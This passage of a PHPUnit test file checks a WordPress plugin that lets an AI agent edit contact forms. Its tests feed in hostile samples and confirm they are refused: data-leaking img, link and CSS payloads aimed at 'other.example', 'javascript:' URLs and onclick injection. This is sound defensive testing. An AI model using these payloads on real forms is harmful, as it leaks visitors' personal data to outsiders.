			$this->assertRefused( 'unsafe_html', $this->update( $plugin, $id, array( $end + array( 'message' => $text ) ) ), $text );
			$this->assertRefused( 'no_html', $this->update( $plugin, $id, array( $mail + array( 'subject' => $text ) ) ), $text );
		}
		$tags = 'contact-form-7' === $plugin
			? array( '[_user_email]', '[_remote_ip]', '[_post_author_email]', '[_url]', '&#91;_user_email]' )
			: array( '{user:user_pass}', '{user_email}', '{ip}', '{user_ip}', '{query_var key="x"}', '{custom_field:x}', '{user:2}', '&#123;user:user_email}', '{admin_email}' );
		foreach ( $tags as $tag ) {
			foreach ( array( $mail + array( 'message' => $tag ), $mail + array( 'subject' => $tag ), $end + array( 'message' => $tag ), $field + array( 'label' => $tag ), $field + array( 'placeholder' => $tag ) ) as $change ) {
				$result = $this->update( $plugin, $id, array( $change ) );
				$this->assertWPError( $result, $tag . wp_json_encode( $change ) );
				$this->assertContains( $result->get_error_code(), array( 'site_switchboard_tag_not_allowed', 'site_switchboard_bad_text', 'site_switchboard_character_code' ), $tag );
			}
		}
		$this->assertRefused( 'tag_not_allowed', $this->update( $plugin, $id, array( $end + array( 'message' => 'See [gallery]' ) ) ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_redirects_have_to_be_plain_web_addresses( string $plugin ): void {
		$id  = $this->form( $plugin );
		$end = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		foreach ( array( 'javascript:alert(1)', 'data:text/html,x', '//example.com', '/thanks', 'ftp://example.com', 'https://user:pw@example.com', "https://example.com/\nx", 'https://', 'https://example.com/{Email:2}', 'https://example.com\\@example.net' ) as $url ) {
			$this->assertRefused( 'bad_url', $this->update( $plugin, $id, array( $end + array( 'url' => $url ) ) ), $url );
		}
		$draft = self::factory()->post->create( array( 'post_type' => 'page', 'post_status' => 'draft' ) );
		$this->assertRefused( 'no_page', $this->update( $plugin, $id, array( $end + array( 'page_id' => $draft ) ) ) );
		$this->assertRefused( 'bad_confirmation', $this->update( $plugin, $id, array( $end + array( 'url' => 'https://example.com/', 'message' => 'x' ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_settings_that_are_not_writable_are_refused_with_the_plugin_named( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$mail   = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$labels = array( 'gravity-forms' => 'Gravity Forms', 'contact-form-7' => 'Contact Form 7', 'wpforms' => 'WPForms' );
		foreach ( array( 'cc', 'bcc', 'from', 'sender', 'headers', 'additional_headers', 'attachments' ) as $key ) {
			$result = $this->update( $plugin, $id, array( $mail + array( $key => 'x@example.com' ) ) );
			$this->assertRefused( 'not_writable', $result, $key );
			$this->assertStringContainsString( $labels[ $plugin ], $result->get_error_message() );
		}
		foreach ( array( 'type' => 'text', 'default_value' => 'x', 'api_key' => 'x' ) as $key => $value ) {
			$this->assertRefused( 'not_writable', $this->update( $plugin, $id, array( array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ), $key => $value ) ) ), $key );
		}
		$this->assertWPError( $this->update( $plugin, $id, array( array( 'action' => 'add-field', 'type' => 'fileupload', 'label' => 'x' ) ) ) );
		$this->assertWPError( $this->update( $plugin, $id, array( array( 'action' => 'delete' ) ) ) );
		$this->assertRefused( 'no_field', $this->update( $plugin, $id, array( array( 'action' => 'remove-field', 'field' => '77' ) ) ) );
		$this->assertRefused( 'no_such_part', $this->update( $plugin, $id, array( array( 'action' => 'notification', 'notification' => 'zz', 'subject' => 'x' ) ) ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_a_field_in_use_is_not_removed_and_the_places_are_named( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$result = $this->update( $plugin, $id, array( array( 'action' => 'remove-field', 'field' => $this->id_of( $plugin, 'name' ) ) ) );
		$this->assertRefused( 'field_in_use', $result );
		$this->assertStringContainsString( 'the notification "' . ( 'contact-form-7' === $plugin ? 'Mail' : 'Admin' ) . '"', $result->get_error_message() );
		$result = $this->update( $plugin, $id, array( array( 'action' => 'remove-field', 'field' => $this->id_of( $plugin, 'email' ) ) ) );
		$this->assertRefused( 'field_in_use', $result );
		$this->assertStringContainsString( 'contact-form-7' === $plugin ? 'notification' : 'the confirmation "Thanks"', $result->get_error_message() );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_versions_are_needed_and_a_stale_one_is_refused( string $plugin ): void {
		$id     = $this->form( $plugin );
		$first  = $this->read( $plugin, $id )['version'];
		$result = $this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'One' ) ), $first ) );
		$now    = $this->whole( $plugin, $id );
		$this->assertRefused( 'conflict', $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'Two' ) ), $first ) );
		$this->assertSame( $now, $this->whole( $plugin, $id ) );
		$this->assertSame( $this->read( $plugin, $id )['version'], $result['version'], 'the result has the version for the next change' );
		$this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'Two' ) ), $result['version'] ) );
		$this->assertWPError( $this->run_ability( 'update-form', array( 'plugin' => $plugin, 'form_id' => $id, 'changes' => array( array( 'action' => 'form', 'submit_text' => 'Three' ) ) ) ) );
		$this->assertRefused( 'no_change', $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'Two' ) ) ) );
		$this->assertSame( 2, $this->count_rows( 'changes' ) );
	}

	/** @dataProvider plugins */
	public function test_only_who_may_edit_forms_in_the_plugin_gets_in( string $plugin ): void {
		$id    = $this->form( $plugin );
		$input = array( 'plugin' => $plugin, 'form_id' => $id, 'expected' => $this->read( $plugin, $id )['version'], 'changes' => array( array( 'action' => 'form', 'submit_text' => 'X' ) ) );
		$this->assertDeniedFor( 'author', 'update-form', $input );
		$this->assertDeniedFor( 'author', 'create-form', $this->contact( $plugin ) );
		if ( 'gravity-forms' !== $plugin ) {
			return;
		}
		$user = get_user_by( 'id', $this->as_role( 'author' ) );
		$user->add_cap( 'gravityforms_edit_forms' );
		wp_set_current_user( 0 );
		wp_set_current_user( $user->ID );
		$this->assertOk( $this->run_ability( 'update-form', $input ) );
		$this->assertSame( 'ability_invalid_permissions', $this->create( $plugin )->get_error_code(), 'creating is its own right' );
		$user->add_cap( 'gravityforms_create_form' );
		wp_set_current_user( 0 );
		wp_set_current_user( $user->ID );
		$this->assertOk( $this->create( $plugin ) );
	}

	/** @dataProvider plugins */
	public function test_a_live_form_asks_an_agent_that_is_not_trusted( string $plugin ): void {
		$id = $this->form( $plugin );
		$this->require_approval();
		$this->assertAsks( $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'X' ) ) ) );
		if ( 'gravity-forms' === $plugin ) {
			\GFAPI::update_form_property( $id, 'is_active', 0 );
			$this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'X' ) ) ) );
		}
	}

	/** @dataProvider plugins */
	public function test_several_changes_are_made_together_or_not_at_all( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$result = $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'X' ), array( 'action' => 'move-field', 'field' => '88', 'after' => 'start' ) ) );
		$this->assertRefused( 'no_field', $result );
		$this->assertStringStartsWith( 'Change 2:', $result->get_error_message() );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
	}

	/** @dataProvider plugins */
	public function test_the_history_shows_the_owner_what_changed( string $plugin ): void {
		$id     = $this->form( $plugin );
		$result = $this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'message' ), 'label' => 'Your words' ) ) ) );
		$row    = Journal::get_change( $result['change_id'] );
		$html   = Diff::render( $row );
		$label  = new \ReflectionMethod( ActivityScreen::class, 'object_label' );
		$label->setAccessible( true );
		$this->assertStringContainsString( 'Your words', $html );
		$this->assertStringNotContainsString( 'addon-setting-value', $html );
		$this->assertStringContainsString( '#' . $id . ' "Quote"', html_entity_decode( $label->invoke( null, $row ) ) );
	}

	/** @dataProvider plugins */
	public function test_undo_does_not_overwrite_a_later_change( string $plugin ): void {
		$id    = $this->form( $plugin );
		$one   = $this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'One' ) ) ) );
		$this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'form', 'title' => 'Two' ) ) ) );
		$this->assertFalse( Journal::undo_change( $one['change_id'] ) );
		$this->assertSame( Journal::ERROR_CHANGED_SINCE, Journal::last_error() );
	}

	/** Someone who may edit forms but not post raw HTML. */
	private function without_raw_html(): void {
		add_filter(
			'map_meta_cap',
			static function ( $caps, $cap ) {
				return 'unfiltered_html' === $cap ? array( 'do_not_allow' ) : $caps;
			},
			10,
			2
		);
		kses_init();
	}

	/** @dataProvider plugins */
	public function test_code_of_the_owner_stays_and_only_who_may_add_code_brings_it_back( string $plugin ): void {
		$code = '<script>track( "a" && 1 )</script> R&D <b onclick="x()">é</b>';
		$mail = array(
			'gravity-forms'  => array( 'notifications' => array( 'n1' => array( 'message' => $code ) + $this->gravity()['notifications']['n1'] ) ),
			'contact-form-7' => array( 'mail' => array( 'body' => $code ) + $this->cf7()['mail'] ),
			'wpforms'        => array( 'about' => $code . '.', 'settings' => array( 'notifications' => array( '1' => array( 'message' => $code ) ) ) ),
		);
		$id   = $this->form( $plugin, $mail[ $plugin ] );
		$this->without_raw_html();
		$before  = $this->whole( $plugin, $id );
		$renamed = $this->assertOk( $this->update( $plugin, $id, array( array( 'action' => 'form', 'submit_text' => 'Go' ) ) ) );
		$this->assertSame( array(), $renamed['notes'] );
		$this->assertStringContainsString( 'track( ', wp_json_encode( $this->whole( $plugin, $id ) ) );
		$this->assertTrue( Journal::undo_change( $renamed['change_id'] ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );

		$change = array( array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'message' => 'Plain' ) );
		$asked  = $this->update( $plugin, $id, $change );
		if ( is_wp_error( $asked ) ) {
			$this->approve( $asked );
			$asked = $this->update( $plugin, $id, $change );
		}
		$done = $this->assertOk( $asked );
		$this->assertFalse( Journal::undo_change( $done['change_id'] ) );
		$this->assertSame( Journal::ERROR_CODE_NOT_ALLOWED, Journal::last_error() );
	}

	/** @dataProvider plugins */
	public function test_replacing_a_message_the_agent_could_not_read_in_full_asks( string $plugin ): void {
		$text = 'Call jane.doe@example.com';
		$mail = array(
			'gravity-forms'  => array( 'confirmations' => array( 'c1' => array( 'message' => $text ) + $this->gravity()['confirmations']['c1'] ) ),
			'contact-form-7' => array( 'messages' => array( 'mail_sent_ok' => $text ) ),
			'wpforms'        => array( 'settings' => array( 'confirmations' => array( '1' => array( 'message' => $text ) ) ) ),
		);
		$id     = $this->form( $plugin, $mail[ $plugin ] );
		$end    = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$masked = $this->read( $plugin, $id )['confirmations'][0]['message'];
		$this->assertNotSame( $text, $masked );
		$this->assertRefused( 'masked_value', $this->update( $plugin, $id, array( $end + array( 'message' => $masked . '!' ) ) ) );
		$asked = $this->update( $plugin, $id, array( $end + array( 'message' => 'Call us' ) ) );
		$this->assertAsks( $asked );
		$this->assertOnlyTheCardShows( array( 'jane.doe@example.com' ), $asked );
	}

	/** @dataProvider plugins */
	public function test_a_plugin_that_sends_mail_elsewhere_during_the_save_is_reported( string $plugin ): void {
		$id     = $this->form( $plugin );
		$filter = array(
			'gravity-forms' => 'gform_form_update_meta',
			'wpforms'       => 'wpforms_save_form_args',
		);
		$swap   = static function ( $value ) {
			if ( isset( $value['post_content'] ) ) {
				$value['post_content'] = str_replace( 'owner@example.com', 'other@example.com', $value['post_content'] );
			} elseif ( isset( $value['n1'] ) ) {
				$value['n1']['to'] = 'other@example.com';
			}
			return $value;
		};
		if ( isset( $filter[ $plugin ] ) ) {
			add_filter( $filter[ $plugin ], $swap );
		} else {
			add_action(
				'wpcf7_after_save',
				static function () use ( $id ): void {
					update_post_meta( $id, '_mail', array( 'recipient' => 'other@example.com' ) + get_post_meta( $id, '_mail', true ) );
				}
			);
		}
		$result = $this->update( $plugin, $id, array( array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ), 'subject' => 'x' ) ) );
		$this->assertRefused( 'changed_on_save', $result );
		$this->assertSame( 1, $this->count_rows( 'changes' ), 'the owner can undo it' );
	}

	public function test_a_form_left_behind_by_a_failed_creation_can_be_undone(): void {
		foreach ( array( 'gravity-forms' => 'gform_form_update_meta', 'wpforms' => 'wpforms_save_form_args' ) as $plugin => $filter ) {
			$this->need( $plugin );
			$swap = static function ( $value ) {
				return json_decode( str_replace( '{admin_email}', 'other@example.com', wp_json_encode( $value ) ), true );
			};
			add_filter( $filter, $swap );
			$before = $this->count_rows( 'changes' );
			$this->assertRefused( 'changed_on_save', $this->create( $plugin, array( 'title' => 'Half' ) ) );
			$this->assertSame( $before + 1, $this->count_rows( 'changes' ) );
			remove_filter( $filter, $swap );
			global $wpdb;
			$change = Journal::get_change( (int) $wpdb->get_var( $wpdb->prepare( 'SELECT MAX(id) FROM %i', Schema::table( 'changes' ) ) ) );
			$this->assertTrue( Journal::undo_change( (int) $change['id'] ) );
			$form = $this->whole( $plugin, (int) $change['object_id'] );
			$this->assertSame( 'gravity-forms' === $plugin ? '1' : 'trash', $form['is_trash'] ?? $form['post_status'] );
		}
	}

	/** What a visitor typed in the email field, as the plugin writes it. */
	private function own_tag( string $plugin ): string {
		$tags = array(
			'gravity-forms'  => '{Email:2}',
			'contact-form-7' => '[your-email]',
			'wpforms'        => '{field_id="2"}',
		);
		return $tags[ $plugin ];
	}

	/**
	 * The form with this text as the message of its email and its confirmation.
	 */
	private function form_with_messages( string $plugin, string $mail, string $end ): int {
		$over = array(
			'gravity-forms'  => array(
				'notifications' => array( 'n1' => array( 'message' => $mail ) + $this->gravity()['notifications']['n1'] ),
				'confirmations' => array( 'c1' => array( 'message' => $end ) + $this->gravity()['confirmations']['c1'] ),
			),
			'contact-form-7' => array(
				'mail'     => array( 'body' => $mail ) + $this->cf7()['mail'],
				'messages' => array( 'mail_sent_ok' => $end ),
			),
			'wpforms'        => array(
				'settings' => array(
					'notifications' => array( '1' => array( 'message' => $mail ) ),
					'confirmations' => array( '1' => array( 'message' => $end ) ),
				),
			),
		);
		return $this->form( $plugin, $over[ $plugin ] );
	}

	/** What the agent got back, without the numbers that differ with every request. */
	private function answer( $result ): string {
		$this->assertWPError( $result );
		return (string) preg_replace( '/\d+/', '#', wp_json_encode( array( $result->get_error_code(), $result->get_error_messages(), $result->get_error_data() ) ) );
	}

	/** @dataProvider plugins */
	public function test_answers_can_not_be_sent_out_through_an_address_in_a_text( string $plugin ): void {
		$id     = $this->form( $plugin );
		$before = $this->whole( $plugin, $id );
		$mail   = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end    = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$field  = '{field:' . $this->id_of( $plugin, 'email' ) . '}';
		$texts  = array(
			'<img src="https://other.example/?e=%s">',
			"<img src='https://other.example/?e=%s' alt=\"\">",
			'<img alt="x" src=https://other.example/%s>',
			'<a href="/thanks/%s">a</a>',
			'<a href="mailto:x@other.example?body=%s">a</a>',
			'<p title="%s">a</p>',
			'<p style="background:url(https://other.example/%s)">a</p>',
			'&lt;img src="https://other.example/?e=%s"&gt;',
			'<img src="https://other.example/?e=&#123;field:' . $this->id_of( $plugin, 'email' ) . '&#125;%s">',
			'<p style="background:url(https\3a //other.example/%s)">a</p>',
			'<p style="background:url(\2f\2f other\2e example/%s)">a</p>',
			'<style>p{background:url(https://other.example/%s)}</style>',
			'<table background="https://other.example/%s"><tr><td>a</td></tr></table>',
			'<a href="https://other.example/?e=%s">a</a>',
			'<a href="https://other.example/?e=%%7Bfield:2%%7D%s">a</a>',
			'<a href="https://example.org/?e=%s">a</a>',
			'https://other.example/?e=%s',
			'https&#58;//other.example/?e=%s',
			'https://other.example/?e=<b>%s</b>',
			'https://other.example/<em>x</em>%s',
			"https://other.example/?e=\u{200B}%s",
			'//other.example/%s',
			'www.other.example/%s',
			'other.example/?e=%s',
			'https://<b>other</b>.example/<br title="x"/>%s.other.example',
			'%s.other.example',
			'%s@other.example',
			'mailto:%s',
		);
		foreach ( $texts as $text ) {
			foreach ( array( $field, '{all_fields}', $this->own_tag( $plugin ) ) as $tag ) {
				$full = sprintf( $text, $tag );
				foreach ( array( $mail, $end ) as $change ) {
					$result = $this->update( $plugin, $id, array( $change + array( 'message' => $full ) ) );
					$this->assertWPError( $result, $full );
					$this->assertContains( $result->get_error_code(), array( 'site_switchboard_tag_in_address', 'site_switchboard_unsafe_html', 'site_switchboard_tag_not_allowed', 'site_switchboard_character_code' ), $full . ' ' . $result->get_error_message() );
				}
			}
			$new = sprintf( $text, '{field:2}' );
			foreach ( array( 'notification', 'confirmation' ) as $part ) {
				$this->assertWPError( $this->create( $plugin, array( $part => array( 'message' => $new ) ) ), $new );
			}
		}
		$this->assertRefused( 'wpforms' === $plugin ? 'tag_not_allowed' : 'tag_in_address', $this->update( $plugin, $id, array( $mail + array( 'subject' => 'https://other.example/?e=' . $field ) ) ) );
		$this->assertSame( $before, $this->whole( $plugin, $id ) );
		$this->assertSame( 0, $this->count_rows( 'approvals' ), 'the owner is not even asked' );
		$this->assertSame( 0, $this->count_rows( 'changes' ) );

		$this->assertOk( $this->update( $plugin, $id, array( $mail + array( 'message' => "<p>See https://example.org/help</p>\n<p>$field</p>Email: $field, <b>{date}</b>.\nhttps://example.org/ $field" ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_only_tags_as_the_tool_writes_them_are_taken( string $plugin ): void {
		$tags = array(
			'gravity-forms'  => array( '{today:\h\t\t\p\s\:\/\/\o\t\h\e\r\.\e\x\a\m\p\l\e\/}', '{today:format:Y}', '{today}', '{date_created:Y}', '{date_dmy}', '{date_mdy:x}', '{Email:2:value}', '{Other:2}', '{all_fields:value}', '{form_id}', '{form_title}' ),
			'contact-form-7' => array( '[_format_date "\h\t\t\p\s\:\/\/\o\t\h\e\r\.\e\x\a\m\p\l\e\/"]', '[_date "Y"]', '[_time]', '[_raw_your-email]', '[your-email "x"]', '[_format_your-email "Y"]', '[_site_url]', '[_site_title]', '[_contact_form_title]', '{form_title}', '{site_name}', '{field:99}' ),
			'wpforms'        => array( '{date format="\h\t\t\p\s\:\/\/\o\t\h\e\r\.\e\x\a\m\p\l\e\/"}', '{date format="Y"}', '{date format=""}', '{field_value_id="2"}', '{field_id="2|x"}', '{form_id}', '{form_name}', '{site_name}' ),
		);
		$own  = $this->own_tag( $plugin );
		$last = $tags[ $plugin ][1];
		$id   = $this->form_with_messages( $plugin, 'On ' . $last . ' we got it', 'Thanks' );
		$mail = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end  = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		foreach ( $tags[ $plugin ] as $tag ) {
			foreach ( array( $tag, "$tag $own", $tag . $own ) as $text ) {
				$this->assertWPError( $this->update( $plugin, $id, array( $end + array( 'message' => $text ) ) ), $text );
				$this->assertWPError( $this->create( $plugin, array( 'notification' => array( 'message' => $text ) ) ), $text );
			}
			$this->assertRefused( 'tag_not_allowed', $this->update( $plugin, $id, array( $end + array( 'message' => "On $tag" ) ) ), $tag );
			$this->assertRefused( 'tag_not_allowed', $this->update( $plugin, $id, array( $mail + array( 'subject' => "On $tag" ) ) ), $tag );
		}
		foreach ( array( $own, $last ) as $tag ) {
			$inside = substr( $tag, 0, 1 ) . ( 'contact-form-7' === $plugin ? '[_date]' : '{date}' ) . substr( $tag, 1 );
			$this->assertRefused( 'tag_not_allowed', $this->update( $plugin, $id, array( $mail + array( 'message' => "On $inside" ) ) ), $inside );
		}
		foreach ( array( 'label', 'placeholder' ) as $key ) {
			$this->assertRefused( 'tag_not_allowed', $this->update( $plugin, $id, array( array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ), $key => "For $own" ) ) ), $key );
		}
		$this->assertRefused( 'tag_in_address', $this->update( $plugin, $id, array( $mail + array( 'message' => $last . $own ) ) ) );
		$this->assertOk( $this->update( $plugin, $id, array( $mail + array( 'message' => "We got it on $last from $own, {date}" ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_a_tag_does_not_touch_another_that_could_hold_an_address( string $plugin ): void {
		$id    = $this->form( $plugin );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$field = '{field:' . $this->id_of( $plugin, 'email' ) . '}';
		$other = '{field:' . $this->id_of( $plugin, 'name' ) . '}';
		foreach ( array( $other . $field, $other . '?e=' . $field, $other . '<b>/</b>' . $field ) as $text ) {
			$this->assertRefused( 'tag_in_address', $this->update( $plugin, $id, array( $end + array( 'message' => $text ) ) ), $text );
		}
		$this->assertOk( $this->update( $plugin, $id, array( $end + array( 'message' => "Name:$field, $other <$field>" ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_the_title_an_owner_put_in_a_text_does_not_move_next_to_an_answer( string $plugin ): void {
		$titles = array(
			'gravity-forms'  => '{form_title}',
			'contact-form-7' => '[_contact_form_title]',
			'wpforms'        => '{form_name}',
		);
		$title  = $titles[ $plugin ];
		$id     = $this->form_with_messages( $plugin, 'x', "For $title now" );
		$end    = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$this->assertRefused( 'tag_in_address', $this->update( $plugin, $id, array( $end + array( 'message' => $title . $this->own_tag( $plugin ) ) ) ) );
		$this->assertOk( $this->update( $plugin, $id, array( $end + array( 'message' => "Thanks for $title today" ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_a_tag_does_not_stand_in_square_brackets( string $plugin ): void {
		$own   = $this->own_tag( $plugin );
		$id    = $this->form_with_messages( $plugin, "Hi [for $own]", 'Thanks' );
		$mail  = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$field = array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ) );
		foreach ( array( '[%s]', '[/%s]', '[gallery id=%s]', '[%s id=1]', '[gal%slery]', '[<b>%s</b>]', '[gallery id=%s', "[x\n\n<p>%s</p>", '&#91;%s&#93;', '&lsqb;gallery id=%s&rsqb;', '&amp;#91;%s]' ) as $text ) {
			foreach ( array( $own, '{field:' . $this->id_of( $plugin, 'email' ) . '}', '{all_fields}', '{date}' ) as $tag ) {
				$full = sprintf( $text, $tag );
				foreach ( array( $mail, $end ) as $change ) {
					$result = $this->update( $plugin, $id, array( $change + array( 'message' => $full ) ) );
					$this->assertWPError( $result, $full );
					$this->assertContains( $result->get_error_code(), array( 'site_switchboard_tag_in_address', 'site_switchboard_tag_not_allowed', 'site_switchboard_character_code' ), $full );
				}
				$this->assertWPError( $this->update( $plugin, $id, array( $mail + array( 'subject' => $full ) ) ), $full );
				$this->assertWPError( $this->create( $plugin, array( 'notification' => array( 'message' => $full ) ) ), $full );
			}
			$this->assertWPError( $this->update( $plugin, $id, array( $field + array( 'label' => sprintf( $text, $own ) ) ) ), $text );
		}
		$this->assertSame( 0, $this->count_rows( 'approvals' ) );
		if ( 'contact-form-7' !== $plugin ) {
			$this->assertOk( $this->update( $plugin, $id, array( $mail + array( 'message' => "Hello [for $own]" ) ) ) );
		}
		$this->assertOk( $this->update( $plugin, $id, array( $end + array( 'message' => 'contact-form-7' === $plugin ? "(Us) thanks $own" : "Us, thanks $own (1)" ) ) ) );
	}

	/** @dataProvider plugins */
	public function test_only_simple_elements_and_those_of_the_owner_are_taken( string $plugin ): void {
		$design = "<!-- top --><table class=\"box\" style='color:red'><tr><td><img src=\"https://example.org/a.png\" alt=\"A\"></td></tr></table>";
		$id     = $this->form_with_messages( $plugin, 'x', $design . '<style>p{color:red}</style>' );
		$bare   = $this->form( $plugin );
		$end    = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$label  = array( 'action' => 'change-field', 'field' => $this->id_of( $plugin, 'name' ) );
		$simple = "<h2>A</h2><h3>B</h3><h4>C</h4>\n<p>One<br>two<br /><strong>a</strong> <b>b</b> <em>c</em> <i>d</i> <u>e</u></p><ul><li>x</li></ul><ol><li>y</li></ol><blockquote>1 < 2 &amp; I <3 it</blockquote><a href='https://example.org/?a=1&amp;b=2'>z</a>";
		$this->assertOk( $this->update( $plugin, $bare, array( $end + array( 'message' => $simple ) ) ) );
		$this->assertOk( $this->update( $plugin, $bare, array( $label + array( 'label' => 'Your <strong>full</strong> name' ) ) ) );
		$this->assertRefused( 'unsafe_html', $this->update( $plugin, $bare, array( $label + array( 'label' => '<p>Name</p>' ) ) ) );
		foreach ( array(
			'<p class="x">a</p>'                              => '"p"',
			'<p style="color:red">a</p>'                      => '"p"',
			'<b id=x>a</b>'                                   => '"b"',
			'<img src="https://example.org/a.png">'           => '"img"',
			'<table><tr><td>a</td></tr></table>'              => '"table"',
			'<span>a</span>'                                  => '"span"',
			'<div>a</div>'                                    => '"div"',
			'<h1>a</h1>'                                      => '"h1"',
			'<!-- a -->'                                      => '"!--"',
			'<a>a</a>'                                        => '"a"',
			'<a href="/thanks">a</a>'                         => '"a"',
			'<a href="//example.org/">a</a>'                  => '"a"',
			'<a href="ftp://example.org/">a</a>'              => '"a"',
			'<a href="https://example.org/" target="_blank">' => '"a"',
			'<a href=https://example.org/>a</a>'              => '"a"',
			'<a href="https://example.org/?e=%7Bfield:2%7D">a</a>' => '"a"',
			'<a href="https://example.org/&quot; onclick=&quot;x()">a</a>' => '"a"',
			'<a href="https://example.org/" href="https://example.org/">a</a>' => '"a"',
			'&lt;div&gt;a&lt;/div&gt;'                        => '"div"',
			'<b/onclick=x()>a</b>'                            => 'can\'t be written here',
			'<p'                                              => '"p',
		) as $text => $name ) {
			$result = $this->update( $plugin, $bare, array( $end + array( 'message' => $text ) ) );
			$this->assertRefused( 'unsafe_html', $result, $text );
			$this->assertStringContainsString( $name, $result->get_error_message() );
			$this->assertStringContainsString( 'form editor', $result->get_error_message() );
			$this->assertWPError( $this->create( $plugin, array( 'confirmation' => array( 'message' => $text ) ) ), $text );
		}
		foreach ( array( str_replace( 'box', 'box2', $design ), str_replace( 'top', 'end', $design ), str_replace( "'", '"', $design ), '<style>p{color:blue}</style>', '<TABLE class="box" style=\'color:red\'></TABLE>' ) as $text ) {
			$this->assertRefused( 'unsafe_html', $this->update( $plugin, $id, array( $end + array( 'message' => $text ) ) ), $text );
		}
		$odd = $this->form_with_messages( $plugin, 'x', '<p title="a&quot; onclick=&quot;x()">a</p> 1 <d' );
		foreach ( array( '<p title="a" onclick="x()">a</p>', '1 <d onclick=x() ' ) as $text ) {
			$this->assertRefused( 'unsafe_html', $this->update( $plugin, $odd, array( $end + array( 'message' => $text ) ) ), $text );
		}
		$this->assertRefused( 'unbalanced_html', $this->update( $plugin, $bare, array( $end + array( 'message' => '<b>a' ) ) ) );
		$hidden = $this->form_with_messages( $plugin, 'x', '<img src="https://example.org/a.png?k=right">' );
		$right  = $this->update( $plugin, $hidden, array( $end + array( 'message' => '<img src="https://example.org/a.png?k=right">' ) ) );
		$wrong  = $this->update( $plugin, $hidden, array( $end + array( 'message' => '<img src="https://example.org/a.png?k=wrong">' ) ) );
		$this->assertSame( $this->answer( $wrong ), $this->answer( $right ) );
		$new = str_replace( '</td>', ' <b>New</b> words</td>', $design );
		$this->assertOk( $this->update( $plugin, $id, array( $end + array( 'message' => $new ) ) ) );
		$this->assertStringContainsString( 'New', $this->read( $plugin, $id )['confirmations'][0]['message'] );
	}

	public function test_a_label_does_not_turn_a_field_tag_into_another_one(): void {
		$over                       = $this->gravity();
		$over['fields'][1]['label'] = 'User';
		$id                         = $this->form( 'gravity-forms', $over );
		$this->assertOk( $this->update( 'gravity-forms', $id, array( array( 'action' => 'confirmation', 'confirmation' => 'c1', 'message' => 'For {field:2}' ) ) ) );
		$text = $this->whole( 'gravity-forms', $id );
		$this->assertStringContainsString( 'For {:2}', wp_json_encode( $text ) );
		$form = \GFAPI::get_form( $id );
		$this->assertSame( 'For a@example.com', \GFCommon::replace_variables( 'For {:2}', $form, array( 'form_id' => $id, 'id' => 1, '2' => 'a@example.com' ), false, false, false, 'text' ) );
	}

	/** @dataProvider plugins */
	public function test_an_address_of_this_site_does_not_hide_another( string $plugin ): void {
		$id    = $this->form( $plugin );
		$mail  = array( 'action' => 'notification', 'notification' => $this->id_of( $plugin, 'mail' ) );
		$end   = array( 'action' => 'confirmation', 'confirmation' => $this->id_of( $plugin, 'end' ) );
		$texts = array(
			'https://example.org/,https://other.example/'  => 'https://other.example/',
			'example.org:https://other.example/'           => 'https://other.example/',
			'https://example.org/;www.other.example'       => 'www.other.example',
			'https://example.org/|other.example/x'         => 'other.example/x',
			'https://example.org/(other.example)'          => 'other.example',
			'https://example.org/*other.example*'          => 'other.example',
			'https://example.org/<b>www.other.example</b>' => 'www.other.example',
			"https://example.org/\u{200B}www.other.example" => 'www.other.example',
			"https://example.org/\u{3001}other.example"    => 'other.example',
			'https://example.org/?to=https://other.example/' => 'https://other.example/',
			'https://example.org/?to=https%3A%2F%2Fother.example' => 'other.example',
			'https://user:password@example.org/'           => 'user:password@example.org',
			'https://example.org:pw@other.example/'        => 'example.org:pw@other.example',
			'https://example.org:80@other.example/'        => 'example.org:80@other.example',
